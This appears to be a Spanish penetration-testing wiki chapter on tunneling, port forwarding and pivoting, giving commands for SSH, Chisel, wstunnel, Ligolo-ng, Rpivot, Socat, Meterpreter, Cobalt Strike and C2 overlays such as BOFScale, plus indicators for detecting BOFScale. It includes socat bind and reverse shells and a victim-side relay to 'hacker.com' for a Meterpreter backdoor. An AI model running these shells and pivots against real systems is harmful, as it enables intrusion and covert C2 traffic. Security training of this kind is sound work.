# <span class="translation-source-anchor" id="tunneling-and-port-forwarding"></span>Tunelización y reenvío de puertos

{{#include ../banners/hacktricks-training.md}}

Para publicar un servicio HTTP o TCP local a través de un retransmisor público, consulta [exponer servicios locales a Internet](expose-local-to-the-internet.md). Este capítulo trata sobre el reenvío y el pivoteo entre hosts.

## <span class="translation-source-anchor" id="nmap-tip"></span>Consejo de Nmap

> [!WARNING]
> La compatibilidad de Nmap con proxies se limita a las conexiones TCP y no afecta a los escaneos de ping, puertos ni detección de SO. Cuando el escáner está detrás de un proxy SOCKS, **desactiva la detección de hosts** (`-Pn`) y usa un **escaneo de conexión TCP** (`-sT`).<sup>[[5]](#references)</sup>

## **Bash**

**Anfitrión -> Salto -> InternoA -> InternoB**

El comando final usa las opciones `-u` e `-i` de Evil-WinRM para identificar la cuenta y el host WinRM; el puerto WinRM predeterminado es 5985.<sup>[[4]](#references)</sup>

```bash
# On the jump server connect the port 3333 to the 5985
mknod backpipe p;
nc -lvnp 5985 0<backpipe | nc -lvnp 3333 1>backpipe

# On InternalA accessible from Jump and can access InternalB
## Expose port 3333 and connect it to the winrm port of InternalB
exec 3<>/dev/tcp/internalB/5985
exec 4<>/dev/tcp/Jump/3333
cat <&3 >&4 &
cat <&4 >&3 &

# From the host, you can now access InternalB from the Jump server
evil-winrm -u username -i Jump
```

## **SSH**

OpenSSH puede reenviar conexiones X11, puertos TCP arbitrarios y sockets de dominio Unix a través de su canal cifrado.<sup>[[6]](#references)</sup>

Conexión gráfica remota mediante SSH (X)

`-Y` habilita el reenvío confiable de X11 y `-C` solicita la compresión de los datos reenviados.<sup>[[6]](#references)</sup>

```bash
ssh -Y -C <user>@<ip> #-Y is less secure but faster than -X
```

### <span class="translation-source-anchor" id="remote-port2port"></span>Port2Port remoto

Abrir un puerto nuevo en el servidor SSH --> Otro puerto

El reenvío remoto (`-R`) escucha en el servidor SSH y se conecta al lado local; la dirección de enlace explícita controla qué interfaces pueden acceder a ese punto de escucha.<sup>[[6]](#references)</sup>

```bash
ssh -R 0.0.0.0:10521:127.0.0.1:1521 user@10.0.0.1 #Local port 1521 accessible in port 10521 from everywhere
```

```bash
ssh -R 0.0.0.0:10521:10.0.0.1:1521 user@10.0.0.1 #Remote port 1521 accessible in port 10521 from everywhere
```

### Port2Port

Puerto local --> Host comprometido (SSH) --> Third_box:Port

El reenvío local (`-L`) escucha en el cliente y se conecta al destino desde el lado del servidor SSH.<sup>[[6]](#references)</sup>

```bash
ssh -i ssh_key <user>@<ip_compromised> -L <attacker_port>:<ip_victim>:<remote_port> [-p <ssh_port>] [-N -f]  #This way the terminal is still in your host
#Example
sudo ssh -L 631:<ip_victim>:631 -N -f -l <username> <ip_compromised>
```

### <span class="translation-source-anchor" id="port2hostnet-proxychains"></span>Puerto a red de hosts (proxychains)

Puerto local --> Host comprometido (SSH) --> Donde sea

El reenvío dinámico (`-D`) crea un punto de escucha SOCKS4/SOCKS5 local cuyas conexiones se abren desde el lado remoto.<sup>[[6]](#references)</sup>

```bash
ssh -f -N -D <attacker_port> <username>@<ip_compromised> #All sent to local port will exit through the compromised server (use as proxy)
```

### <span class="translation-source-anchor" id="multi-hop-with-proxyjump"></span>Saltos múltiples con ProxyJump

`-J`/`ProxyJump` se conecta al objetivo a través de uno o más hosts de salto separados por comas. Las opciones de reenvío siguen perteneciendo a la conexión SSH final, por lo que el punto de escucha SOCKS de abajo abre conexiones a destinos desde `internal-target`, no desde el primer bastión. Esto evita iniciar sesión en un host bastión y ejecutar allí un segundo cliente SSH.<sup>[[6]](#references)</sup>

```bash
# Reach the final SSH server through two bastions
ssh -J user1@jump1:22,user2@jump2:22 user3@internal-target

# Create a local SOCKS proxy whose connections exit from internal-target
ssh -J user1@jump1,user2@jump2 -N -D 127.0.0.1:1080 user3@internal-target
```

Las opciones específicas de los hosts bastión deben colocarse en `~/.ssh/config`; la configuración de la línea de comandos destinada al host de destino no se aplica automáticamente a los hosts intermedios.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="reverse-port-forwarding"></span>Reenvío inverso de puertos

Esto resulta útil para obtener shells inversas de hosts internos a través de una DMZ hasta tu host:

El ajuste `GatewayPorts` del servidor controla si un reenvío remoto puede enlazarse a direcciones que no sean de loopback; su valor predeterminado es `no`.<sup>[[7]](#references)</sup>

```bash
ssh -i dmz_key -R <dmz_internal_ip>:443:0.0.0.0:7000 root@10.129.203.111 -vN
# Now you can send a rev to dmz_internal_ip:443 and capture it in localhost:7000
# Note that port 443 must be open
# Also, remmeber to edit the /etc/ssh/sshd_config file on Ubuntu systems
# and change the line "GatewayPorts no" to "GatewayPorts yes"
# to be able to make ssh listen in non internal interfaces in the victim (443 in this case)
```

### <span class="translation-source-anchor" id="vpn-tunnel"></span>Túnel VPN

Este ejemplo basado en la cuenta root crea dispositivos de túnel en ambos hosts. El servidor debe permitir el reenvío tun y la cuenta seleccionada debe tener acceso al dispositivo tun; `PermitRootLogin yes` es una forma de usar aquí la cuenta `root`.<sup>[[6]](#references)[[7]](#references)</sup>\
`PermitRootLogin yes`\
`PermitTunnel yes`

```bash
ssh root@server -w any:any #This will create Tun interfaces in both devices
ip addr add 1.1.1.2/32 peer 1.1.1.1 dev tun0 #Client side VPN IP
ip link set tun0 up #Activate the client side network interface
ip addr add 1.1.1.1/32 peer 1.1.1.2 dev tun0 #Server side VPN IP
ip link set tun0 up #Activate the server side network interface
```

Habilita el reenvío en el servidor

```bash
echo 1 > /proc/sys/net/ipv4/ip_forward
iptables -t nat -A POSTROUTING -s 1.1.1.2 -o eth0 -j MASQUERADE
```

Establece una ruta nueva en el cliente

```
route add -net 10.0.0.0/16 gw 1.1.1.1
```

> [!NOTE]
> **Seguridad: ataque Terrapin (CVE-2023-48795)**  
> OpenSSH 9.6 incorporó una extensión strict-KEX para contrarrestar el ataque de Terrapin a la integridad durante la fase inicial del transporte. Actualiza ambos extremos siempre que sea posible y sigue las recomendaciones del proveedor para las implementaciones anteriores, en lugar de dar por sentado que un canal reenviado está protegido únicamente por la versión.<sup>[[8]](#references)</sup>

## SSHUTTLE

Puedes **tunelizar** todo el **tráfico** a una **subred** a través de un host mediante **ssh** .\
Por ejemplo, reenviar todo el tráfico dirigido a 10.10.10.0/24

`sshuttle` ofrece un proxy transparente sobre SSH y permite seleccionar subredes y usar un comando SSH personalizado, como se muestra a continuación.<sup>[[9]](#references)</sup>

```bash
pip install sshuttle
sshuttle -r user@host 10.10.10.10/24
```

Conéctate con una clave privada

```bash
sshuttle -D -r user@host 10.10.10.10 0/0 --ssh-cmd 'ssh -i ./id_rsa'
# -D : Daemon mode
```

## Meterpreter

El comando `portfwd` de Metasploit admite el reenvío local y remoto, mientras que su módulo de proxy SOCKS está diseñado para funcionar con rutas de sesión o `autoroute` y, en estos ejemplos, escucha de forma predeterminada en el puerto 1080.<sup>[[10]](#references)[[11]](#references)[[12]](#references)</sup>

### Port2Port

Puerto local --> Host comprometido (sesión activa) --> Tercer_host:Puerto

```bash
# Inside a meterpreter session
portfwd add -l <attacker_port> -p <Remote_port> -r <Remote_host>
```

### SOCKS

```bash
background# meterpreter session
route add <IP_victim> <Netmask> <Session> # (ex: route add 10.10.10.14 255.255.255.0 8)
use auxiliary/server/socks_proxy
run #Proxy port 1080 by default
echo "socks4 127.0.0.1 1080" > /etc/proxychains.conf #Proxychains
```

Otra forma:

```bash
background #meterpreter session
use post/multi/manage/autoroute
set SESSION <session_n>
set SUBNET <New_net_ip> #Ex: set SUBNET 10.1.13.0
set NETMASK <Netmask>
run
use auxiliary/server/socks_proxy
set VERSION 4a
run #Proxy port 1080 by default
echo "socks4 127.0.0.1 1080" > /etc/proxychains.conf #Proxychains
```

## Cobalt Strike

Beacon de Cobalt Strike puede retransmitir conexiones SOCKS4a/SOCKS5 a través de un Beacon; `rportfwd` se enlaza en el host comprometido, mientras que `rportfwd_local` inicia la conexión con el destino desde el cliente de Cobalt Strike.<sup>[[13]](#references)[[14]](#references)</sup>

### <span class="translation-source-anchor" id="socks-proxy"></span>Proxy SOCKS

Abre un puerto en el servidor Team Server en las interfaces que deben enrutar el tráfico a través del Beacon.<sup>[[13]](#references)</sup>

```bash
beacon> socks 1080
[+] started SOCKS4a server on: 1080

# Set port 1080 as proxy server in proxychains.conf
proxychains nmap -n -Pn -sT -p445,3389,5985 10.10.17.25
```

### rPort2Port

> [!WARNING]
> En este caso, el **puerto se abre en el host del Beacon**, no en el servidor Team Server, y el tráfico se envía al servidor Team Server y desde allí al host:puerto indicado.<sup>[[14]](#references)</sup>

```bash
rportfwd [bind port] [forward host] [forward port]
rportfwd stop [bind port]
```

El manual de reenvío inverso señala el siguiente comportamiento:<sup>[[14]](#references)</sup>

- El reenvío inverso de puertos de Beacon está diseñado para **canalizar el tráfico al servidor Team Server, no para retransmitirlo entre máquinas individuales**.
- El tráfico se **canaliza dentro del tráfico C2 de Beacon**, incluidos los enlaces P2P.
- Los puertos altos suelen evitar las restricciones de los puertos privilegiados, pero siguen aplicándose las políticas del sistema operativo de destino y las restricciones de los servicios que ya están escuchando.

### <span class="translation-source-anchor" id="rport2port-local"></span>local de rPort2Port

> [!WARNING]
> En este caso, el **puerto se abre en el host del Beacon**, no en el servidor Team Server, y el **tráfico se envía al cliente de Cobalt Strike** (no al servidor Team Server) y desde allí al host:puerto indicado.<sup>[[14]](#references)</sup>

```bash
rportfwd_local [bind port] [forward host] [forward port]
rportfwd_local stop [bind port]
```

## <span class="translation-source-anchor" id="yggdrasil-userspace-overlay-with-yggstack"></span>Superposición de espacio de usuario Yggdrasil con yggstack

[Yggstack](https://github.com/yggdrasil-network/yggstack) se une a la red mallada IPv6 cifrada de Yggdrasil sin una interfaz TUN ni privilegios de administrador. Proporciona un servidor SOCKS5 local para conexiones a la superposición y reenvío TCP en ambas direcciones.<sup>[[64]](#references)</sup> El pivote debe poder acceder a un par configurado, y el punto de conexión del operador también debe unirse a la red mallada para acceder a su dirección de superposición.<sup>[[65]](#references)</sup>

Genera una configuración y añade un URI de par accesible a su sección `Peers`, luego elige el modo de escucha SOCKS o de exposición de puertos remotos.<sup>[[64]](#references)[[65]](#references)</sup> Este último expone un servicio vinculado a `127.0.0.1:8080` en el puerto `18080` de la dirección Yggdrasil del nodo, no en la Internet pública. En una red mallada pública, otros nodos de la superposición pueden acceder al servicio expuesto, por lo que la conexión con un par no constituye un límite de control de acceso.<sup>[[64]](#references)[[66]](#references)</sup> Los comandos que aparecen a continuación son ejecuciones alternativas del mismo nodo.<sup>[[64]](#references)</sup>

```bash
./yggstack -genconf > yggdrasil.conf
# Add a peer URI to the Peers section of yggdrasil.conf first.
./yggstack -useconffile yggdrasil.conf -socks 127.0.0.1:1080
./yggstack -useconffile yggdrasil.conf -remote-tcp 18080:127.0.0.1:8080
```

Un agente Go puede integrar la pila de espacio de usuario en lugar de iniciar un proceso `yggstack` independiente. ESET documentó una implementación que generaba una identidad Ed25519 nueva en cada inicio, cambiando su dirección IPv6 de superposición, y configuraba `NodeInfo` vacío junto con `NodeInfoPrivacy` para limitar los metadatos del nodo divulgados. Se comunicaba con un punto de conexión HTTPS dentro de la red mallada y podía exponer un servidor TCP local a través de su dirección de superposición.<sup>[[64]](#references)[[67]](#references)</sup>

La superposición puede ocultar el destino final de una observación ordinaria del tráfico saliente, pero no las conexiones con los pares ni la dirección IP de origen que estos pueden ver. Yggdrasil no proporciona anonimato.<sup>[[66]](#references)[[67]](#references)</sup> Consulta [privacidad de red y conectividad anónima](../privacy/network-privacy-and-anonymous-connectivity.md) para conocer la diferencia entre transporte cifrado y anonimato.

## <span class="translation-source-anchor" id="tailcat-accountless-userspace-tcp-forwarding"></span>Tailcat: reenvío TCP de espacio de usuario sin cuenta

Tailcat utiliza el plano de datos de WireGuard, la traversía de NAT y DERP de Tailscale, sin el plano de control de Tailscale. No requiere una cuenta de Tailscale ni privilegios de administrador, y no instala rutas en el host ni cambia el DNS. A diferencia de [Tailscale Serve/Funnel](expose-local-to-the-internet.md#tailscale-funnel--serve) o del [tailnet de BOFScale](#bofscale---cdn-fronted-in-process-tailnet) integrado en el proceso, el servidor comparte una *dirección de tailcat* por un canal externo. El cliente usa esa dirección para acceder a un puerto ofrecido por el nodo remoto.<sup>[[62]](#references)</sup>

Para un servicio TCP que ya escucha en el puerto `4444` del nodo remoto, inicia allí `serve` y pasa la dirección que muestra a `forward` en el cliente. El segundo comando se enlaza de forma predeterminada a `127.0.0.1:18080`, por lo que un proceso local que solo admite sockets TCP normales puede conectarse a ese puerto de loopback mientras Tailcat transporta su tráfico al puerto remoto `4444`.<sup>[[62]](#references)</sup> Los números de puerto no son especiales para Tailcat.<sup>[[62]](#references)</sup>

```bash
# Remote node with a service on localhost:4444
tailcat serve 4444
# Client node; replace the placeholder with the address printed above
tailcat forward <tc-address> 18080:4444
```

La dirección contiene la clave pública WireGuard del servidor y, de forma predeterminada en las versiones actuales, una clave precompartida. Trátala como una credencial: un servidor sin restricciones acepta a cualquier par que conozca la dirección. Una dirección efímera deja de funcionar cuando se cierra el servidor. Una clave `default` guardada hace que `serve` reutilice una dirección estable en ejecuciones posteriores, así que revisa el mensaje de inicio y restringe los clientes con `serve --allow` si la dirección pudiera quedar expuesta.<sup>[[62]](#references)</sup>

Las conexiones pueden usar una ruta UDP directa o un relé DERP. Esto evita tener que usar un dominio C2 dedicado, pero no hace desaparecer la actividad de red.<sup>[[62]](#references)[[63]](#references)</sup>

## <span class="translation-source-anchor" id="bofscale---cdn-fronted-in-process-tailnet"></span>BOFScale: tailnet integrado en el proceso y con fachada de CDN

[BOFScale](https://github.com/NetSPI/BOFscale) ejecuta una superposición Tailscale modificada dentro de un implante C2 de Windows sin instalar un controlador TUN ni un servicio. Sus tres componentes son un BOF-PE `c-shared` `tailscaled` asíncrono en CGo, un pequeño BOF-PE en C++ que se comunica con la API local y un puente TCP-a-SOCKS5 asíncrono `socksportfwd`.<sup>[[53]](#references)[[54]](#references)</sup>

### <span class="translation-source-anchor" id="cdn-compatible-ts2021-and-derp"></span>TS2021 y DERP compatibles con CDN

Tailscale normalmente utiliza actualizaciones HTTP propietarias para el canal de control TS2021 basado en Noise y el relé DERP. BOFScale conserva esos flujos de bytes, pero los transporta mediante WebSockets RFC 6455, usando `Sec-WebSocket-Protocol: ts2021` o `derp`, de modo que un origen Headscale/DERP controlado por el operador pueda estar detrás de una CDN que solo acepta actualizaciones WebSocket estándar. El cliente parcheado reintenta TS2021 mediante WebSockets tras un HTTP `500`, reintenta DERP tras un HTTP `426` y hace que el conector WebSocket de DERP respete la configuración del proxy del host; el BOF establece `TS_DEBUG_DERP_WS_CLIENT=1` para omitir el primer intento, que se sabe que falla.<sup>[[53]](#references)[[54]](#references)</sup>

La CDN y el proxy de origen deben conservar las actualizaciones WebSocket para `/ts2021` y `/derp`, reenviar `/key` como HTTP normal y desactivar los tiempos de espera internos de lectura/escritura, ya que las sesiones de relé pueden permanecer abiertas indefinidamente. La configuración de Headscale incluida habilita `verify_clients`, publica únicamente el mapa DERP integrado del operador y deja `derp.urls` vacío para evitar recurrir a relés operados por Tailscale.<sup>[[53]](#references)[[54]](#references)</sup>

### <span class="translation-source-anchor" id="in-process-daemon-and-named-pipe-control"></span>Demonio integrado en el proceso y control mediante canalización con nombre

Salvo que se indique lo contrario, el punto de entrada del BOF inicia `tailscaled` con `-tun=userspace-networking`, `-state mem:` y `-no-logs-no-support`, y luego crea una canalización con nombre basada en un UUID. Redirige stdout/stderr de Go a través de una canalización del sistema operativo a la API de salida de Beacon, de modo que el demonio completo y el entorno de ejecución de Go permanecen residentes, pero el estado y los registros no se escriben en un directorio de Tailscale.<sup>[[53]](#references)[[54]](#references)</sup>

El cliente ligero reproduce la API local HTTP/1.0 de Tailscale a través de esa canalización. Abre la tubería con `SECURITY_SQOS_PRESENT | SECURITY_IMPERSONATION` porque la capa `safesocket` del daemon suplanta al cliente de la tubería, envía `Tailscale-Cap: 125` y asigna la API local a `up`, `down`, `status`, anuncio de rutas y operaciones de apagado.<sup>[[53]](#references)[[54]](#references)</sup>

> [!WARNING]
> No descargues un BOF-PE de Go asignado manualmente en memoria después de pedir al daemon que se apague: las gorutinas del runtime y del recolector de basura pueden seguir ejecutándose desde memoria que el cargador desasigna. Ejecuta `tailscaled` en un proceso desechable y termina ese proceso para realizar la limpieza final.<sup>[[54]](#references)</sup>

### <span class="translation-source-anchor" id="bridge-host-originated-traffic-through-userspace-socks5"></span>Puentea el tráfico originado en el host mediante SOCKS5 en espacio de usuario

Las conexiones entrantes de tailnet y las rutas de subred anunciadas funcionan dentro de la pila de red en espacio de usuario, pero los procesos normales del host comprometido no tienen una ruta del sistema operativo hacia la red superpuesta. Por lo tanto, `socksportfwd` escucha en un puerto TCP accesible desde la víctima, negocia SOCKS5 `NO AUTH` con el listener `0.0.0.0:1080` del daemon, envía `CONNECT` a un destino de tailnet y retransmite ambos sentidos de forma asíncrona. Si el destino es un nombre de MagicDNS, usa `ATYP_DOMAIN`, lo que permite que `tailscaled` resuelva el nombre sin exponerlo al resolvedor de Windows.<sup>[[53]](#references)[[54]](#references)</sup>

A continuación se muestra un flujo operativo mínimo; tanto el nodo del operador como el implante deben usar los binarios parcheados, porque Tailscale estándar no puede atravesar este diseño de CDN.<sup>[[53]](#references)[[54]](#references)</sup>

```bash
HEADSCALE_HOSTNAME=<cdn-hostname> docker compose up
# Start tailscaled as an asynchronous BOF and copy its printed pipe name
tailscaled
tailscale --socket '\\.\pipe\<uuid>' up --auth-key <key> --login-server https://<cdn-hostname>
tailscale --socket '\\.\pipe\<uuid>' set --advertise-routes <victim-cidr>
socksportfwd --t <operator-magicdns-name> --tp 8888 --p 8888
```

El reenvío local puede separar el listener de autenticación aparente de la herramienta de retransmisión: obliga a una máquina a autenticarse en el puerto enlazado del host comprometido, reenvía el tráfico por la tailnet a `ntlmrelayx`, y lo retransmite después a AD CS, LDAP, HTTP, SMB u otro destino compatible. Consulta [Coacción NTLM mediante WebDAV](../windows-hardening/ntlm/places-to-steal-ntlm-creds.md#webdav-auth-coercion--credential-validation-via-davclntdlldavsetcookie) y [retransmisión ESC8 a AD CS](../windows-hardening/active-directory-methodology/ad-certificates/domain-escalation.md#ntlm-relay-to-ad-cs-http-endpoints--esc8) para conocer las etapas específicas de cada vulnerabilidad; BOFScale solo proporciona el transporte.<sup>[[54]](#references)</sup>

### <span class="translation-source-anchor" id="detection"></span>Detección

Busca la combinación de indicadores, no uno solo: un runtime de Go en un proceso que normalmente no está basado en Go, una tubería UUID con SDDL permisivo `D:(A;;GA;;;WD)`, un listener SOCKS inesperado en `0.0.0.0:1080` y conexiones TLS WebSocket de larga duración a direcciones CDN. Si inspeccionas TLS, señala `Sec-WebSocket-Protocol: derp` o `ts2021` cuando el proceso propietario no sea un servicio `tailscaled` autorizado. Las reglas `bofscale.yar` del repositorio proporcionan firmas de memoria para los tres componentes BOF-PE.<sup>[[53]](#references)[[54]](#references)</sup>

## reGeorg

[https://github.com/sensepost/reGeorg](https://github.com/sensepost/reGeorg)

El proyecto proporciona endpoints de túnel web como `tunnel.aspx`, `tunnel.ashx`, `tunnel.jsp` y `tunnel.php`; carga un endpoint compatible antes de iniciar el proxy local.<sup>[[15]](#references)</sup>

```bash
python reGeorgSocksProxy.py -p 8080 -u http://upload.sensepost.net:8080/tunnel/tunnel.jsp
```

## Chisel

Puedes descargarlo desde la página de versiones de [https://github.com/jpillora/chisel](https://github.com/jpillora/chisel)\
Chisel transporta tráfico TCP/UDP por HTTP mediante una conexión protegida con SSH; usa versiones compatibles del cliente y el servidor, y verifica la sintaxis de los comandos de la versión seleccionada.<sup>[[16]](#references)</sup>

### SOCKS

```bash
./chisel server -p 8080 --reverse #Server -- Attacker
./chisel-x64.exe client 10.10.14.3:8080 R:socks #Client -- Victim
#And now you can use proxychains with port 1080 (default)

./chisel server -v -p 8080 --socks5 #Server -- Victim (needs to have port 8080 exposed)
./chisel client -v 10.10.10.10:8080 socks #Attacker
```

### <span class="translation-source-anchor" id="port-forwarding"></span>Reenvío de puertos

```bash
./chisel_1.7.6_linux_amd64 server -p 12312 --reverse #Server -- Attacker
./chisel_1.7.6_linux_amd64 client 10.10.14.20:12312 R:4505:127.0.0.1:4505 #Client -- Victim
```

## wstunnel

[`wstunnel`](https://github.com/erebe/wstunnel) transporta reenvíos estáticos o dinámicos mediante WebSocket, HTTP/2 o WebTransport (HTTP/3 sobre QUIC). Las compilaciones actuales admiten TCP, UDP, sockets Unix, stdio, SOCKS5, proxy HTTP y escuchas de proxy transparente en Linux, tanto en modo directo como inverso.<sup>[[52]](#references)</sup>

### <span class="translation-source-anchor" id="reverse-socks5-pivot"></span>Pivote SOCKS5 inverso

Ejecuta el servidor en el atacante y haz que el pivote se conecte hacia fuera con `-R`. En esta dirección, el escuchador SOCKS5 se crea en el **servidor** , mientras que las conexiones solicitadas se originan en la red del **cliente/pivote** .<sup>[[52]](#references)</sup>

```bash
# Attacker: use a certificate valid for pivot.example
wstunnel server --tls-certificate cert.pem --tls-private-key key.pem wss://0.0.0.0:443

# Pivot: expose an attacker-side, loopback-only SOCKS5 listener
wstunnel client --tls-verify-certificate \
  -R 'socks5://127.0.0.1:1080' wss://pivot.example:443

# Attacker
proxychains nmap -n -Pn -sT -p 445,3389 10.10.10.0/24
```

Un reenvío estático inverso usa la misma dirección. Por ejemplo, lo siguiente expone `10.10.10.20:445`, tal como lo alcanza el pivote, en el puerto de loopback `8445` del atacante:<sup>[[52]](#references)</sup>

```bash
wstunnel client --tls-verify-certificate \
  -R 'tcp://127.0.0.1:8445:10.10.10.20:445' wss://pivot.example:443
```

### <span class="translation-source-anchor" id="egress-and-transport-details"></span>Detalles de salida y transporte

- Añade `-p http://user:pass@proxy:8080` al cliente para atravesar un proxy HTTP explícito. Usa `socks5h://127.0.0.1:1080` en clientes como `curl` (o habilita el DNS a través del proxy en la aplicación) para que los nombres internos se resuelvan más allá del túnel, en lugar de filtrarse al resolvedor local.<sup>[[52]](#references)</sup>
- `wss://` selecciona WebSocket protegido con TLS. Un cliente `https://` selecciona HTTP/2, pero el almacenamiento en búfer o la conversión a HTTP/1 por parte de proxies inversos/CDN suele interrumpir el flujo bidireccional; al probar este modo, expón directamente el servidor wstunnel.<sup>[[52]](#references)</sup>
- `wts://` selecciona WebTransport sobre QUIC. Inicia el servidor con `--enable-webtransport` (o una URL de escucha `wts://`) y permite UDP en el puerto de escucha. Este modo no puede atravesar un proxy HTTP `CONNECT` convencional, porque ese proxy transporta TCP.<sup>[[52]](#references)</sup>

> [!WARNING]
> El proyecto original advierte que no se debe considerar que su certificado autofirmado integrado proteja la privacidad. Es preferible usar un certificado personalizado válido junto con `--tls-verify-certificate` (o mTLS), mantener los escuchadores del proxy en loopback salvo que el acceso remoto sea intencional y tunelizar protocolos ya seguros cuando la confidencialidad sea importante.<sup>[[52]](#references)</sup>

## Ligolo-ng

[https://github.com/nicocha30/ligolo-ng](https://github.com/nicocha30/ligolo-ng)

La guía de inicio rápido de Ligolo-ng documenta una interfaz TUN en el proxy, la validación de la huella digital del certificado del agente y la configuración de rutas para la red tunelizada.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="tunneling"></span>Tunelización

```bash
# Start proxy server and automatically generate self-signed TLS certificates -- Attacker
sudo ./proxy -selfcert
# Create an interface named "ligolo" -- Attacker
interface_create --name "ligolo"
# Print the currently used certificate fingerprint -- Attacker
certificate_fingerprint
# Start the agent with certification validation -- Victim
./agent -connect <ip_proxy>:11601 -v -accept-fingerprint <fingerprint>
# Select the agent -- Attacker
session
1
# Start the tunnel on the proxy server -- Attacker
tunnel_start --tun "ligolo"
# Display the agent's network configuration -- Attacker
ifconfig
# Create a route to the agent's specified network -- Attacker
interface_add_route --name "ligolo" --route <network_address_agent>/<netmask_agent>
# Display the tun interfaces -- Attacker
interface_list
```

### <span class="translation-source-anchor" id="agent-binding-and-listening"></span>Enlace y escucha del agente

Ligolo-ng permite añadir escuchadores en el agente que reenvían a una dirección del lado del proxy, y su rango reservado `240.0.0.0/4` se puede enrutar para acceder a los servicios locales del agente.<sup>[[18]](#references)[[19]](#references)</sup>

```bash
# Establish a tunnel from the proxy server to the agent
# Create a TCP listening socket on the agent (0.0.0.0) on port 30000 and forward incoming TCP connections to the proxy (127.0.0.1) on port 10000 -- Attacker
listener_add --addr 0.0.0.0:30000 --to 127.0.0.1:10000 --tcp
# Display the currently running listeners on the agent -- Attacker
listener_list
```

### <span class="translation-source-anchor" id="access-agents-local-ports"></span>Acceder a los puertos locales del agente

```bash
# Establish a tunnel from the proxy server to the agent
# Create a route to redirect traffic for 240.0.0.1 to the Ligolo-ng interface to access the agent's local services -- Attacker
interface_add_route --name "ligolo" --route 240.0.0.1/32
```

## Rpivot

[https://github.com/klsecservices/rpivot](https://github.com/klsecservices/rpivot)

Rpivot inicia el túnel inverso desde la víctima y expone un proxy SOCKS4 en la dirección de loopback del atacante; su archivo README también documenta las credenciales y las opciones de hash para proxies NTLM.<sup>[[20]](#references)</sup>

```bash
attacker> python server.py --server-port 9999 --server-ip 0.0.0.0 --proxy-ip 127.0.0.1 --proxy-port 1080
```

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999
```

Pivotar a través de un **proxy NTLM**

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999 --ntlm-proxy-ip <proxy_ip> --ntlm-proxy-port 8080 --domain CONTOSO.COM --username Alice --password P@ssw0rd
```

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999 --ntlm-proxy-ip <proxy_ip> --ntlm-proxy-port 8080 --domain CONTOSO.COM --username Alice --hashes 9b9850751be2515c8231e5189015bbe6:49ef7638d69a01f26d96ed673bf50c45
```

## **Socat**

[https://github.com/andrew-d/static-binaries](https://github.com/andrew-d/static-binaries)

Socat combina tipos de dirección como `TCP-LISTEN`, `EXEC`, `SOCKS4A`, `OPENSSL` y `PROXY`; los ejemplos siguientes combinan esos puntos de conexión documentados.<sup>[[21]](#references)</sup>

### <span class="translation-source-anchor" id="bind-shell"></span>Shell enlazada

```bash
victim> socat TCP-LISTEN:1337,reuseaddr,fork EXEC:bash,pty,stderr,setsid,sigint,sane
attacker> socat FILE:`tty`,raw,echo=0 TCP4:<victim_ip>:1337
```

### <span class="translation-source-anchor" id="reverse-shell"></span>Shell inversa

```bash
attacker> socat TCP-LISTEN:1337,reuseaddr FILE:`tty`,raw,echo=0
victim> socat TCP4:<attackers_ip>:1337 EXEC:bash,pty,stderr,setsid,sigint,sane
```

### Port2Port

```bash
socat TCP4-LISTEN:<lport>,fork TCP4:<redirect_ip>:<rport> &
```

### <span class="translation-source-anchor" id="port2port-through-socks"></span>Port2Port a través de socks

```bash
socat TCP4-LISTEN:1234,fork SOCKS4A:127.0.0.1:google.com:80,socksport=5678
```

### <span class="translation-source-anchor" id="meterpreter-through-ssl-socat"></span>Meterpreter a través de SSL Socat

```bash
#Create meterpreter backdoor to port 3333 and start msfconsole listener in that port
attacker> socat OPENSSL-LISTEN:443,cert=server.pem,cafile=client.crt,reuseaddr,fork,verify=1 TCP:127.0.0.1:3333
```

```bash
victim> socat.exe TCP-LISTEN:2222 OPENSSL,verify=1,cert=client.pem,cafile=server.crt,connect-timeout=5|TCP:hacker.com:443,connect-timeout=5
#Execute the meterpreter
```

Puedes atravesar un **proxy sin autenticación** con el tipo de dirección `PROXY` documentado de socat, ejecutando esta línea en lugar de la anterior en la consola de la víctima.<sup>[[21]](#references)</sup>

```bash
OPENSSL,verify=1,cert=client.pem,cafile=server.crt,connect-timeout=5|PROXY:hacker.com:443,connect-timeout=5|TCP:proxy.lan:8080,connect-timeout=5
```

[https://funoverip.net/2011/01/reverse-ssl-backdoor-with-socat-and-metasploit/](https://funoverip.net/2011/01/reverse-ssl-backdoor-with-socat-and-metasploit/)

### <span class="translation-source-anchor" id="ssl-socat-tunnel"></span>Túnel SSL Socat

**Consola /bin/sh**

Crea certificados en ambos extremos: cliente y servidor

```bash
# Execute these commands on both sides
FILENAME=socatssl
openssl genrsa -out $FILENAME.key 1024
openssl req -new -key $FILENAME.key -x509 -days 3653 -out $FILENAME.crt
cat $FILENAME.key $FILENAME.crt >$FILENAME.pem
chmod 600 $FILENAME.key $FILENAME.pem
```

```bash
attacker-listener> socat OPENSSL-LISTEN:433,reuseaddr,cert=server.pem,cafile=client.crt EXEC:/bin/sh
victim> socat STDIO OPENSSL-CONNECT:localhost:433,cert=client.pem,cafile=server.crt
```

### <span class="translation-source-anchor" id="remote-port2port-1"></span>Port2Port remoto

Conecta el puerto SSH local (22) al puerto 443 del equipo atacante

```bash
attacker> sudo socat TCP4-LISTEN:443,reuseaddr,fork TCP4-LISTEN:2222,reuseaddr #Redirect port 2222 to port 443 in localhost
victim> while true; do socat TCP4:<attacker>:443 TCP4:127.0.0.1:22 ; done # Establish connection with the port 443 of the attacker and everything that comes from here is redirected to port 22
attacker> ssh localhost -p 2222 -l www-data -i vulnerable #Connects to the ssh of the victim
```

## Plink.exe

Plink es la herramienta de conexión de línea de comandos de PuTTY, con opciones de reenvío SSH similares a `ssh`.<sup>[[22]](#references)</sup>

Usa `-P` en mayúscula para el puerto SSH. `-pw` se conserva por compatibilidad, pero expone la contraseña en la lista de procesos; siempre que sea posible, es preferible usar autenticación con clave o `-pwfile`.<sup>[[22]](#references)[[23]](#references)</sup>

Como este binario se ejecutará en la víctima y es un cliente SSH, habilita el servicio SSH y el puerto para la conexión inversa; el siguiente comando usa `-R` para reenviar un puerto accesible localmente al equipo atacante.<sup>[[22]](#references)</sup>

```bash
echo y | plink.exe -l <Our_valid_username> -pw <valid_password> [-P <port>] -R <port_ in_our_host>:<next_ip>:<final_port> <your_ip>
